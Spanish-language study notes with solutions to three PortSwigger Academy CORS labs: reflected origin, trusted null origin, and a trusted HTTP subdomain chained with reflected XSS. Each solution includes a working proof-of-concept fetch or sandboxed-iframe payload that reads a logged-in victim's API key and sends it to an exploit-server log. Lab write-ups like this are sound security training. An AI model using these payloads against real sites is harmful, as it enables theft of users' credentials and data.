---
tipo: fuente
autor: "PortSwigger"
url: "https://portswigger.net/web-security/cors"
formato: curso
leido: 
aliases:
  - PortSwigger CORS
tags:
  - dominio/web
---

# @portswigger-cors-labs

## De qué va

Academy de PortSwigger, módulo **Cross-origin resource sharing (CORS)**. Tres labs: reflejo del origen, origen `null` confiado, y protocolo inseguro confiado. Ejes en [[MOC - CORS]].

## Progresión del módulo

Reflejo del origen con credenciales → confianza en `Origin: null` → confianza en subdominio HTTP (encadena XSS).

## Labs

### CORS vulnerability with basic origin reflection

> [!example]- Solución
> **Aísla:** reflejo del origen → [[CORS - reflejo del origen con credenciales]]
>
> 1. `GET /accountDetails` devuelve la API key y responde con `Access-Control-Allow-Credentials: true`. Pruebo mandar un `Origin` arbitrario: el server lo **refleja** en `Access-Control-Allow-Origin`.
> 2. Reflejo + credenciales = cualquier origen puede leer la respuesta autenticada de la víctima.
> 3. **PoC** (exploit server): `fetch('https://TARGET/accountDetails',{credentials:'include'}).then(r=>r.text()).then(t=>location='/log?key='+encodeURIComponent(t))`.
> 4. **Confirma:** entregado a la víctima logueada, su API key llega al log del exploit server.

^reflejo-origen

### CORS vulnerability with trusted null origin

> [!example]- Solución
> **Aísla:** `Origin: null` confiado → [[CORS - reflejo del origen con credenciales]]
>
> 1. El server no refleja cualquier origen, pero **sí confía** en `Origin: null` (con credenciales).
> 2. Genero una petición con `Origin: null` desde un iframe `sandbox`: el sandbox sin `allow-same-origin` fuerza ese origen.
> 3. **PoC** (exploit server):
>    ```html
>    <iframe sandbox="allow-scripts allow-top-navigation allow-forms" srcdoc="<script>
>      fetch('https://TARGET/accountDetails',{credentials:'include'})
>        .then(r=>r.text()).then(t=>location='https://EXPLOIT/log?key='+encodeURIComponent(t))
>    </script>"></iframe>
>    ```
> 4. **Confirma:** la API key llega al log.

^null-origin

### CORS vulnerability with trusted insecure protocols

> [!example]- Solución
> **Aísla:** subdominio HTTP confiado → [[CORS - reflejo del origen con credenciales]] + [[XSS - reflejado]]
>
> 1. El server confía en **cualquier subdominio**, incluso por HTTP. Un atacante no controla un subdominio… salvo que haya un XSS reflejado en uno.
> 2. Encuentro un XSS reflejado en `http://stock.TARGET` (p. ej. en el chequeo de stock de producto).
> 3. Inyecto ahí el script de robo CORS: como corre en un subdominio confiado, el `fetch` con credenciales a la API es aceptado.
> 4. **PoC:** redirigir a la víctima a `http://stock.TARGET/?productId=<XSS que hace el fetch a /accountDetails y exfiltra>`.
> 5. **Confirma:** la API key llega al log.

^protocolo-inseguro

## Qué me llevo

- [ ] Validar → [[CORS - reflejo del origen con credenciales]] (`probado:` → fecha, `contexto: portswigger-academy`)
- [ ] Hueco de detección (`Origin` no registrado por defecto) ya documentado en [[MOC - CORS]]

## Notas

Alta confianza en los tres. El hueco azul estructural (el `Origin` no se loguea) está anotado en el MOC.
